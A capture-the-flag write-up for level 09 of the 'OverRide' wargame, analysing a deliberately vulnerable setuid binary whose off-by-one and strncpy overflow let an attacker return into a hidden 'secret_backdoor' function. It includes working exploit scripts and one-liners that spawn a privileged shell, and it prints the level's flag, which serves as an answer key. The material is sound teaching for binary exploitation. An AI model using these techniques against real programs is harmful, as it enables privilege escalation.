# OverRide - Level 09: Write-Up & Methodology


## Table of Contents
1. [Binary Analysis](#1-binary-analysis)
2. [Understanding the Vulnerability](#2-understanding-the-vulnerability)
3. [Method 1: Direct Offset Calculation (200 bytes padding)](#3-method-1-direct-offset-calculation)
4. [Method 2: Structural Analysis (140+40+4+8+8 padding)](#4-method-2-structural-analysis)
5. [How I Deduced This Path](#5-how-i-deduced-this-path)
6. [The Route I Followed](#6-the-route-i-followed)
7. [Key Concepts to Focus On](#7-key-concepts-to-focus-on)
8. [Exploit Scripts](#8-exploit-scripts)
9. [Flag](#9-flag)

---

## 1. Binary Analysis

### 1.1 Security Checks
```bash
level09@OverRide:~$ checksec --file=./level09
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   No canary found   NX enabled    PIE enabled     No RPATH   No RUNPATH   /home/users/level09/level09
```

**Key Observations:**
- **NX enabled**: Stack is non-executable. Cannot inject shellcode directly.
- **PIE enabled**: Position Independent Executable. BUT `randomize_va_space = 0`, so addresses are fixed at runtime.
- **No Stack Canary**: No protection against stack buffer overflows.
- **Partial RELRO**: GOT is writable, but we don't need it for this exploit.

### 1.2 File Information
```bash
level09@OverRide:~$ file ./level09
./level09: setuid setgid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), 
dynamically linked (uses shared libs), for GNU/Linux 2.6.24, 
BuildID[sha1]=0xa1a3a49786f29814c5abd4fc6d7a685800a3d454, not stripped
```

**Not stripped** = function names and symbols are preserved. This makes reverse engineering much easier.

### 1.3 Functions Discovered
```bash
level09@OverRide:~$ echo 'info functions' | gdb -q level09
0x000055555555488c  secret_backdoor
0x00005555555548c0  handle_msg
0x0000555555554932  set_msg
0x00005555555549cd  set_username
0x0000555555554aa8  main
```

**Critical Finding:** `secret_backdoor` function exists! This is our target.

---

## 2. Understanding the Vulnerability

### 2.1 Program Flow in C

```c
// ============ STRUCTURE DEFINITION ============
// The program uses a message structure like this:
struct msg_struct {
    char message[140];      // Offset 0x00  - 140 bytes
    char username[40];      // Offset 0x8C  - 40 bytes  (0x8C = 140)
    int  len_message;       // Offset 0xB4  - 4 bytes   (0xB4 = 180)
    // ... padding to align to 8 bytes
    // Saved RBP at offset ~0xC0 from struct start
    // Return address follows
};

// ============ MAIN FUNCTION ============
int main() {
    puts("--------------------------------------------\n"
         "|   ~Welcome to l33t-m$n ~    v1337        |\n"
         "--------------------------------------------");
    handle_msg();
    return 0;
}

// ============ HANDLE_MSG FUNCTION ============
void handle_msg() {
    struct msg_struct mail;     // Allocated at rbp-0xC0 (192 bytes total)

    // Zero out username field (40 bytes)
    memset(&mail.username, 0, 40);

    // Set default message length to 140 (0x8C)
    mail.len_message = 140;

    // Call functions with pointer to mail struct
    set_username(&mail);
    set_msg(&mail);

    puts(">: Msg sent!");
}

// ============ SET_USERNAME FUNCTION ============
void set_username(struct msg_struct *msg) {
    char buffer[128];           // Local buffer at rbp-0x90
    int i = 0;

    memset(buffer, 0, 128);

    puts(">: Msg @Unix-Dude");
    printf(">>: ");
    fgets(buffer, 128, stdin);  // Read up to 128 bytes

    // DANGEROUS LOOP: Off-by-one vulnerability!
    // The condition is i <= 40 (0x28), which allows 41 iterations
    // But username array is only 40 bytes (indices 0-39)
    // Index 40 writes BEYOND username into len_message!
    for (i = 0; i <= 40; i++) {
        if (buffer[i] == '\0') break;
        msg->username[i] = buffer[i];  // When i=40, overwrites len_message!
    }

    printf(">: Welcome, %s", msg->username);
}

// ============ SET_MSG FUNCTION ============
void set_msg(struct msg_struct *msg) {
    char buffer[1024];          // Large local buffer at rbp-0x400

    memset(buffer, 0, 1024);

    puts(">: Msg @Unix-Dude");
    printf(">>: ");
    fgets(buffer, 1024, stdin); // Read up to 1024 bytes

    // CRITICAL: Uses msg->len_message as copy length!
    // If we corrupted len_message, we can copy WAY more than 140 bytes
    strncpy(msg->message, buffer, msg->len_message);
}

// ============ SECRET_BACKDOOR FUNCTION ============
void secret_backdoor() {
    char buffer[128];           // Local buffer at rbp-0x80

    fgets(buffer, 128, stdin);  // Read command from stdin
    system(buffer);             // EXECUTE IT! This is our goal
}
```

### 2.2 Memory Layout

```
High Addresses
+-------------------------------+  <- RBP of main()
|      Saved Return Address     |  <- Return to __libc_start_main
+-------------------------------+
|        Saved RBP (main)       |
+-------------------------------+
|                               |
|      handle_msg() stack       |
|                               |
+-------------------------------+  <- RBP of handle_msg (0x7fffffffe5c0)
|      Saved Return Address     |  <- Return to main+21 (TARGET TO OVERWRITE)
+-------------------------------+  <- 0x7fffffffe5c8
|        Saved RBP              |  <- handle_msg's RBP
+-------------------------------+  <- 0x7fffffffe5c0
|                               |
|      Alignment Padding        |  <- ~8 bytes
|                               |
+-------------------------------+  <- 0x7fffffffe5b8
|      msg.len_message (int)    |  <- 4 bytes, offset 0xB4 from struct start
+-------------------------------+  <- 0x7fffffffe5b4
|                               |
|      msg.username[40]           |  <- 40 bytes, offset 0x8C from struct start
|                               |
+-------------------------------+  <- 0x7fffffffe58C
|                               |
|      msg.message[140]         |  <- 140 bytes, starts at struct base
|                               |
+-------------------------------+  <- 0x7fffffffe500 (struct start)
|                               |
|                               |
Low Addresses
```

### 2.3 The Vulnerability Chain

**Vulnerability 1: Off-by-one in set_username()**
- Loop condition: `i <= 40` (should be `i < 40`)
- This allows writing to `username[40]`, which is actually `len_message`!
- We can set `len_message` to ANY value (0-255) by controlling byte at position 40

**Vulnerability 2: Unbounded strncpy in set_msg()**
- `strncpy()` uses `msg->len_message` as the copy length
- If we set `len_message` to a large value (e.g., 0xFF = 255), it copies 255 bytes
- But `msg->message` is only 140 bytes!
- This overflows into username, len_message, saved RBP, and RETURN ADDRESS!

**Exploit Chain:**
```
[Corrupt len_message via username] -> [Use corrupted len to overflow message] -> [Overwrite return address] -> [Redirect to secret_backdoor]
```

---

## 3. Method 1: Direct Offset Calculation

### 3.1 Discovery Process

**Step 1: Find the struct base address**
```bash
(gdb) break *handle_msg+95    # Break before set_msg call
(gdb) run
(gdb) x/x $rdi               # RDI holds the struct pointer
0x7fffffffe500: 0x0a         # Struct starts at 0x7fffffffe500
```

**Step 2: Find the return address location**
```bash
(gdb) info frame
Stack level 0, frame at 0x7fffffffe5d0:
 rip = 0x55555555491f in handle_msg; saved rip 0x555555554abd
 called by frame at 0x7fffffffe5e0
 Arglist at 0x7fffffffe5c0, args: 
 Locals at 0x7fffffffe5c0, Previous frame's sp is 0x7fffffffe5d0
 Saved registers:
  rbp at 0x7fffffffe5c0, rip at 0x7fffffffe5c8
```

**Step 3: Calculate the offset**
```
Return address location: 0x7fffffffe5c8
Struct base address:     0x7fffffffe500
Offset = 0x7fffffffe5c8 - 0x7fffffffe500 = 0xC8 = 200 bytes
```

So we need to write 200 bytes to reach the return address, then 8 more bytes for the address itself.

### 3.2 Exploit Construction

```python
# Method 1: Direct offset calculation
# Username: 40 bytes padding + 1 byte to corrupt len_message
username = b"A" * 40 + b"\xff"  # \xff = 255, allows copying 255 bytes

# Message: 200 bytes padding + 8 bytes return address
# The 200 bytes fills from struct start (0x7fffffffe500) to return address (0x7fffffffe5c8)
message = b"A" * 200 + b"\x8c\x48\x55\x55\x55\x55\x00\x00"
# secret_backdoor address: 0x000055555555488c (little-endian)

# After the exploit, we need to send a command for secret_backdoor's system()
command = b"/bin/sh\n"
```

### 3.3 Why 200 bytes?

```
Struct layout from base:
- message[140]:     0x00 - 0x8B  (140 bytes)
- username[40]:     0x8C - 0xB3  (40 bytes)
- len_message:      0xB4 - 0xB7  (4 bytes)
- padding:          0xB8 - 0xBF  (8 bytes, for alignment)
- saved RBP:        0xC0 - 0xC7  (8 bytes)
- return address:   0xC8 - 0xCF  (8 bytes)  <-- TARGET!

Total to return address: 0xC8 = 200 bytes
```

### 3.4 Working Exploit (Method 1)

```bash
(python -c 'print("A" * 40 + "\xff" + "\n" + "A" * 200 + "\x8c\x48\x55\x55\x55\x55\x00\x00" + "\n" + "/bin/sh")'; cat) | ./level09
```

**Breakdown:**
1. `"A" * 40` - Fill username field (40 bytes)
2. `"\xff"` - Corrupt len_message to 255 (allows copying 255 bytes)
3. `"\n"` - End of username input
4. `"A" * 200` - Padding to reach return address
5. `"\x8c\x48\x55\x55\x55\x55\x00\x00"` - secret_backdoor address (0x55555555488c)
6. `"\n"` - End of message input
7. `"/bin/sh"` - Command for secret_backdoor's system() call
8. `cat` - Keep stdin open for interactive shell

---

## 4. Method 2: Structural Analysis

### 4.1 Discovery Process

This method analyzes the structure layout more carefully:

```
From the assembly:
- handle_msg allocates 192 bytes: sub rsp, 0xC0
- username starts at: rbp-0xC0 + 0x8C = rbp-0x34
- len_message is at: rbp-0xC0 + 0xB4 = rbp-0x0C

In set_username:
- Loop copies to [msg + i + 0x8C]
- When i=40, writes to [msg + 40 + 0x8C] = [msg + 0xB4] = len_message

In set_msg:
- Reads len_message from [msg + 0xB4]
- Copies [len_message] bytes to [msg + 0x00]
```

### 4.2 Detailed Offset Calculation

```
To overwrite return address, we need to fill:
1. message[140]          = 140 bytes
2. username[40]            = 40 bytes  
3. len_message[4]          = 4 bytes
4. alignment padding[8]   = 8 bytes
5. saved RBP[8]            = 8 bytes
6. return address[8]       = 8 bytes  <-- TARGET

Total = 140 + 40 + 4 + 8 + 8 + 8 = 208 bytes

But wait! The message copy starts at message[0], so:
- To reach return address: 140 + 40 + 4 + 8 + 8 = 200 bytes
- Then 8 bytes for the address itself
```

### 4.3 Alternative Padding Calculation

Some write-ups calculate it as:
```
message buffer: 140 bytes
username buffer: 40 bytes
len_message: 4 bytes
padding to align RBP: 8 bytes (to make total 192 = 0xC0)
saved RBP: 8 bytes
return address: 8 bytes

Total padding before return address: 140 + 40 + 4 + 8 = 192 bytes
Wait, that's the total struct size...

Actually, the correct calculation:
- From message[0] to return address = 200 bytes (0xC8)
- This includes: 140 (message) + 40 (username) + 4 (len) + 8 (pad) + 8 (saved RBP)
```

### 4.4 Working Exploit (Method 2)

```bash
# Create payload file
python -c "print 'A' * 40 + '\xD0'" > tmp
# \xD0 = 208 (0xD0) - some write-ups use this instead of 0xFF

python -c "print 'B' * 200 + '\x00\x00\x55\x55\x55\x55\x48\x8c'[::-1]" >> tmp
# [::-1] reverses the bytes for little-endian

(cat tmp; cat) | ./level09
```

**Why 0xD0 (208)?**
- 208 = 0xD0 = 200 (padding) + 8 (return address)
- Some write-ups use this to copy exactly enough to overwrite the return address
- But 0xFF (255) is safer as it gives more room

### 4.5 Another Variant

```bash
(python -c 'print("A" * 40 + "\xff" + "\n" + "A" * (140 + 40 + 4 + 8 + 8) + "\x8c\x48\x55\x55\x55\x55\x00\x00" + "\n" + "/bin/sh" + "\n")'; cat) | ./level09
```

Here `140 + 40 + 4 + 8 + 8 = 200` bytes of padding, same as Method 1 but calculated structurally.

---

## 5. How I Deduced This Path

### 5.1 Initial Reconnaissance

**What I did first:**
1. Ran the binary to see what it does - it asks for username and message
2. Checked security features with `checksec` - found NX and PIE enabled
3. Checked if ASLR is actually active: `cat /proc/sys/kernel/randomize_va_space` → `0`
   - **Critical finding**: ASLR is disabled! PIE addresses are predictable.
4. Listed functions with GDB - discovered `secret_backdoor`!

### 5.2 Why I Looked for secret_backdoor

**Mental model:** "If this is a CTF/pwn challenge, there's likely a hidden function that gives a shell."

The function name `secret_backdoor` is a dead giveaway:
- It calls `fgets` then `system`
- This is a classic "win function" pattern
- Our goal is to redirect execution to it

### 5.3 Identifying the Vulnerability Path

**Step-by-step deduction:**

1. **No stack canary** → Stack buffer overflow is possible
2. **NX enabled** → Cannot execute shellcode on stack
3. **PIE but no ASLR** → Addresses are fixed, can hardcode addresses
4. **Need to reach secret_backdoor** → Must find a way to overwrite return address

5. **Analyzed set_username:**
   - Reads 128 bytes but copies with loop `i <= 40`
   - Wait, 40 iterations for a 40-byte field... that's off-by-one!
   - The 41st byte (index 40) writes past the username array

6. **Analyzed set_msg:**
   - Uses `strncpy` with `msg->len_message` as length
   - If we can control `len_message`, we control how much is copied
   - `strncpy` with large length = effective `memcpy` = buffer overflow!

7. **Connected the dots:**
   - Corrupt `len_message` via username off-by-one
   - Use corrupted `len_message` to overflow message buffer
   - Overflow reaches return address
   - Overwrite return address with `secret_backdoor`

---

## 6. The Route I Followed

### Phase 1: Static Analysis (30 minutes)
1. **Disassembled all functions** using GDB
2. **Mapped the control flow**: main → handle_msg → set_username → set_msg
3. **Identified key variables**:
   - `rbp-0xC0` = struct base
   - `rbp-0x0C` = len_message
   - `rbp-0x34` = username start (rbp-0xC0 + 0x8C)
4. **Found the off-by-one**: `cmp DWORD PTR [rbp-0x4], 0x28` + `jle` (jump if less or equal)
   - 0x28 = 40, so loop runs while i ≤ 40, meaning 41 iterations (0-40)

### Phase 2: Dynamic Analysis (45 minutes)
1. **Set breakpoints** in handle_msg to inspect stack
2. **Fed test input** "A" * 30 to see where it lands
3. **Examined stack layout** with `x/300wx $rbp-0xC0`
4. **Located struct base** at `0x7fffffffe500`
5. **Located return address** at `0x7fffffffe5c8`
6. **Calculated offset**: 200 bytes

### Phase 3: Exploit Development (30 minutes)
1. **Tested username corruption**: Sent 40 "A" + "\xff"
2. **Verified len_message change**: Checked memory at `msg+0xB4`
3. **Crafted message payload**: 200 bytes padding + return address
4. **Tested locally**: Got segmentation fault at first (wrong address)
5. **Fixed endianness**: Used little-endian format for address
6. **Added interactive shell**: Used `(payload; cat) | ./level09` pattern

### Phase 4: Flag Extraction (5 minutes)
1. Ran exploit successfully
2. Got shell as user `end`
3. Read flag: `cat /home/users/end/.pass`

---

## 7. Key Concepts to Focus On

### 7.1 Off-by-One Vulnerabilities
```c
// VULNERABLE:
for (int i = 0; i <= n; i++) {  // Writes n+1 elements!
    arr[i] = value;
}

// SAFE:
for (int i = 0; i < n; i++) {   // Writes exactly n elements
    arr[i] = value;
}
```

**Why it matters:** Even a single byte overflow can corrupt adjacent variables, leading to cascading vulnerabilities.

### 7.2 Integer Overflow → Buffer Overflow
```c
// VULNERABLE PATTERN:
strncpy(dest, src, len);  // If len is attacker-controlled and large,
                          // this becomes an effective memcpy!
```

**Key insight:** `strncpy` is only safe if the length is properly bounded. If an attacker controls the length, it provides no protection.

### 7.3 Stack Layout Understanding
```
+------------------+
| Return Address   |  <- Control this = control execution
+------------------+
| Saved RBP        |  <- Frame pointer
+------------------+
| Local Variables  |  <- Your buffer might be here
|                  |
+------------------+
```

**Critical skill:** Being able to read assembly and map it to C code, then to memory layout.

### 7.4 PIE vs ASLR
- **PIE**: Binary is position-independent (can load at random base)
- **ASLR**: Operating system feature that randomizes memory layout
- **If ASLR is disabled** (`randomize_va_space = 0`), PIE binaries still load at fixed addresses!
- **Always check:** `cat /proc/sys/kernel/randomize_va_space`

### 7.5 Return-Oriented Programming (ROP) Basics
Since NX is enabled, we can't execute shellcode. Instead:
1. Find existing code that does what we want (`secret_backdoor`)
2. Overwrite return address to jump to that code
3. This is a simple form of ROP (just one "gadget")

### 7.6 The `(payload; cat) | program` Pattern
```bash
(python -c 'print("exploit")'; cat) | ./program
```
- `python -c` generates the exploit payload
- `cat` keeps stdin open so you can interact with the shell
- The pipe `|` sends everything to the program's stdin

---

## 8. Exploit Scripts

### 8.1 Python 2 Exploit (Method 1)
```python
#!/usr/bin/env python2
# exploit_method1.py

import struct

# Corrupt len_message with off-by-one
username = "A" * 40 + "\xff"

# Padding to return address + secret_backdoor address
# Address: 0x000055555555488c
padding = "A" * 200
ret_addr = struct.pack("<Q", 0x000055555555488c)

# Command for secret_backdoor's system()
cmd = "/bin/sh"

payload = username + "\n" + padding + ret_addr + "\n" + cmd + "\n"
print(payload)
```

**Usage:**
```bash
(python2 exploit_method1.py; cat) | ./level09
```

### 8.2 Python 3 Exploit (Method 1)
```python
#!/usr/bin/env python3
# exploit_method1_py3.py

import struct

# Corrupt len_message with off-by-one
username = b"A" * 40 + b"\xff"

# Padding to return address + secret_backdoor address
padding = b"A" * 200
ret_addr = struct.pack("<Q", 0x000055555555488c)

# Command for secret_backdoor's system()
cmd = b"/bin/sh\n"

payload = username + b"\n" + padding + ret_addr + b"\n" + cmd

import sys
sys.stdout.buffer.write(payload)
```

**Usage:**
```bash
(python3 exploit_method1_py3.py; cat) | ./level09
```

### 8.3 Python 2 Exploit (Method 2 - Structural)
```python
#!/usr/bin/env python2
# exploit_method2.py

import struct

# Method 2: Using structural offsets
# username: 40 bytes + len_message override
username = "A" * 40 + "\xd0"  # 0xD0 = 208

# message: fill structure completely
# 140 (message) + 40 (username) + 4 (len) + 8 (pad) + 8 (rbp) = 200
# Then overwrite return address
message_padding = "B" * 200
ret_addr = struct.pack("<Q", 0x000055555555488c)

cmd = "/bin/sh"

payload = username + "\n" + message_padding + ret_addr + "\n" + cmd + "\n"
print(payload)
```

**Usage:**
```bash
(python2 exploit_method2.py; cat) | ./level09
```

### 8.4 One-Liner Exploits

**Method 1 (200 bytes padding):**
```bash
(python -c 'print("A"*40 + "\xff" + "\n" + "A"*200 + "\x8c\x48\x55\x55\x55\x55\x00\x00" + "\n" + "/bin/sh")'; cat) | ./level09
```

**Method 2 (structural calculation):**
```bash
(python -c 'print("A"*40 + "\xff" + "\n" + "A"*(140+40+4+8+8) + "\x8c\x48\x55\x55\x55\x55\x00\x00" + "\n" + "/bin/sh")'; cat) | ./level09
```

**Method 2 variant (using 0xD0):**
```bash
python -c "print 'A'*40 + '\xd0'" > /tmp/payload
python -c "print 'B'*200 + '\x00\x00\x55\x55\x55\x55\x48\x8c'[::-1]" >> /tmp/payload
(cat /tmp/payload; cat) | ./level09
```

---

## 9. Flag

```
j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE
```

---

## Appendix A: Assembly Reference

### Main Function
```asm
0x0000000000000aa8 <+0>:     push   rbp
0x0000000000000aa9 <+1>:     mov    rbp,rsp
0x0000000000000aac <+4>:     lea    rdi,[rip+0x15d]        # 0xc10
0x0000000000000ab3 <+11>:    call   0x730 <puts@plt>
0x0000000000000ab8 <+16>:    call   0x8c0 <handle_msg>
0x0000000000000abd <+21>:    mov    eax,0x0
0x0000000000000ac2 <+26>:    pop    rbp
0x0000000000000ac3 <+27>:    ret
```

### Handle_msg Function
```asm
0x00000000000008c0 <+0>:     push   rbp
0x00000000000008c1 <+1>:     mov    rbp,rsp
0x00000000000008c4 <+4>:     sub    rsp,0xc0              # 192 bytes
0x00000000000008cb <+11>:    lea    rax,[rbp-0xc0]        # struct base
0x00000000000008d2 <+18>:    add    rax,0x8c              # &username
0x00000000000008d8 <+24>:    mov    QWORD PTR [rax],0x0   # zero username
...
0x00000000000008ff <+63>:    mov    DWORD PTR [rbp-0xc],0x8c  # len_message = 140
0x0000000000000906 <+70>:    lea    rax,[rbp-0xc0]
0x000000000000090d <+77>:    mov    rdi,rax
0x0000000000000910 <+80>:    call   0x9cd <set_username>
0x0000000000000915 <+85>:    lea    rax,[rbp-0xc0]
0x000000000000091c <+92>:    mov    rdi,rax
0x000000000000091f <+95>:    call   0x932 <set_msg>
```

### Set_username Function (Vulnerable Loop)
```asm
0x0000000000000a6a <+157>:   cmp    DWORD PTR [rbp-0x4],0x28  # compare with 40
0x0000000000000a6e <+161>:   jg     0xa81 <set_username+180>  # jump if GREATER (not >=!)
0x0000000000000a70 <+163>:   mov    eax,DWORD PTR [rbp-0x4]
0x0000000000000a73 <+166>:   cdqe
0x0000000000000a75 <+168>:   movzx  eax,BYTE PTR [rbp+rax*1-0x90]
0x0000000000000a7d <+176>:   test   al,al
0x0000000000000a7f <+178>:   jne    0xa46 <set_username+121>  # continue if not null
...
0x0000000000000a5f <+146>:   mov    BYTE PTR [rdx+rax*1+0x8c],cl  # msg->username[i] = buffer[i]
```

**Key instruction:** `jg` (jump if greater) NOT `jge` (jump if greater or equal)!
- This means the loop continues when i <= 40, allowing 41 writes (indices 0-40)

### Secret_backdoor Function
```asm
0x000000000000088c <+0>:     push   rbp
0x000000000000088d <+1>:     mov    rbp,rsp
0x0000000000000890 <+4>:     add    rsp,0xffffffffffffff80  # sub rsp, 0x80
0x0000000000000894 <+8>:     mov    rax,QWORD PTR [rip+0x20171d]
0x000000000000089b <+15>:    mov    rax,QWORD PTR [rax]
0x000000000000089e <+18>:    mov    rdx,rax
0x00000000000008a1 <+21>:    lea    rax,[rbp-0x80]          # buffer
0x00000000000008a5 <+25>:    mov    esi,0x80                # size 128
0x00000000000008aa <+30>:    mov    rdi,rax
0x00000000000008ad <+33>:    call   0x770 <fgets@plt>       # read command
0x00000000000008b2 <+38>:    lea    rax,[rbp-0x80]
0x00000000000008b6 <+42>:    mov    rdi,rax
0x00000000000008b9 <+45>:    call   0x740 <system@plt>      # execute command!
0x00000000000008be <+50>:    leave
0x00000000000008bf <+51>:    ret
```

---

## Appendix B: Common Pitfalls

1. **Wrong endianness**: x86-64 is little-endian. Address `0x55555555488c` becomes `\x8c\x48\x55\x55\x55\x55\x00\x00`

2. **Forgetting to keep stdin open**: Without `cat` after the payload, the shell exits immediately

3. **Wrong offset calculation**: Always verify with GDB: `p $rbp-0xC0` and `info frame`

4. **Not checking ASLR**: Even with PIE, if ASLR is disabled, addresses are predictable

5. **Off-by-one confusion**: `i <= 40` means 41 iterations (0 through 40), not 40

---

## Appendix C: Tools Used

- `gdb` - GNU Debugger for dynamic analysis
- `checksec` (from pwntools or similar) - Check binary protections
- `file` - Identify file type
- `strings` - Extract strings from binary (typo: `string` doesn't exist!)
- Python 2/3 - Payload generation

---

*End of Write-Up. Good luck with the next levels!*
